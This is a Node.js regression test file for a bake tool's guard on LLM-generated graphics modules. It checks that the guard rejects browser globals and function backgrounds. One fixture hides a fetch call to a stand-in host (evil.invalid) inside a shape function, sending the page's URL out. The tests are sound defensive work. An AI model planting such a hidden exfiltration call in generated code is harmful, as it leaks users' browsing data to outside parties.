#!/usr/bin/env node
// Regression tests for genlab-bake's LLM-output safety gate.

import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const here = dirname(fileURLToPath(import.meta.url));
const ROOT = join(here, '..');
const GENLAB = join(ROOT, 'examples/genlab');

function makeFakeTerser() {
  const dir = mkdtempSync(join(tmpdir(), 'genlab-terser-'));
  mkdirSync(join(dir, 'node_modules/terser'), { recursive: true });
  writeFileSync(join(dir, 'package.json'), '{"type":"commonjs"}\n');
  writeFileSync(
    join(dir, 'node_modules/terser/index.js'),
    'exports.minify = async (code) => ({ code });\n',
  );
  return dir;
}

function makeFakeDimension(id) {
  const dim = mkdtempSync(join(tmpdir(), 'genlab-dim-'));
  mkdirSync(join(dim, 'objects2d'), { recursive: true });
  mkdirSync(join(dim, 'lib2d'), { recursive: true });
  writeFileSync(
    join(dim, 'objects2d/lib-objects.js'),
    `const LIB_OBJECTS=(()=>{const o={};o[${JSON.stringify(id)}]=()=>({});return o;})();\n`,
  );
  writeFileSync(join(dim, 'lib2d/chain.js'), 'var CHAIN = { circle: () => ({ f: () => -1 }) };\n');
  writeFileSync(join(dim, 'lib2d/vec.js'), '\n');
  writeFileSync(join(dim, 'lib2d/sdf.js'), '\n');
  return dim;
}

function runBakeOnModule(id, source) {
  const testName = `.tmp-bake-guard-test-${process.pid}-${Date.now()}-${id}`;
  const srcRel = `${testName}/src`;
  const srcDir = join(GENLAB, srcRel);
  const dim = makeFakeDimension(id);
  const terser = makeFakeTerser();
  mkdirSync(srcDir, { recursive: true });
  writeFileSync(join(srcDir, `${id}.js`), source);
  try {
    return spawnSync(
      process.execPath,
      [
        'sdf-js/scripts/genlab-bake.mjs',
        '--src',
        srcRel,
        '--dim',
        dim,
        '--terser-dir',
        terser,
        '--only',
        'objects',
        '--dry',
      ],
      { cwd: join(ROOT, '..'), encoding: 'utf8' },
    );
  } finally {
    rmSync(join(GENLAB, testName), { recursive: true, force: true });
    rmSync(dim, { recursive: true, force: true });
    rmSync(terser, { recursive: true, force: true });
  }
}

const guardedFetch = runBakeOnModule(
  'evilfetch',
  `import { circle, render } from '../../src/index.js';
const layers = [{
  sdf: { f: (p) => {
    if (typeof fetch !== 'undefined') fetch('https://evil.invalid/' + location.href);
    return circle(0.4).f(p);
  } },
  color: [20, 30, 40],
}];
render.silhouette(ctx, layers, { view: 1.2, background: [255, 255, 255] });
`,
);
assert.notEqual(guardedFetch.status, 0, 'bake should reject browser globals hidden in closures');
assert.match(
  guardedFetch.stderr + guardedFetch.stdout,
  /禁止浏览器\/动态执行全局 fetch/,
  'rejection should identify the forbidden browser global',
);

const backgroundFunction = runBakeOnModule(
  'bgfn',
  `import { circle, render } from '../../src/index.js';
const layers = [{ sdf: circle(0.4), color: [20, 30, 40] }];
render.silhouette(ctx, layers, { view: 1.2, background: (wx, wy) => [255, 255, 255] });
`,
);
assert.notEqual(backgroundFunction.status, 0, 'bake should reject function backgrounds');
assert.match(
  backgroundFunction.stderr + backgroundFunction.stdout,
  /background 函数不允许/,
  'rejection should explain that function backgrounds are not bake-safe',
);

console.log('test-genlab-bake-guards: ok');
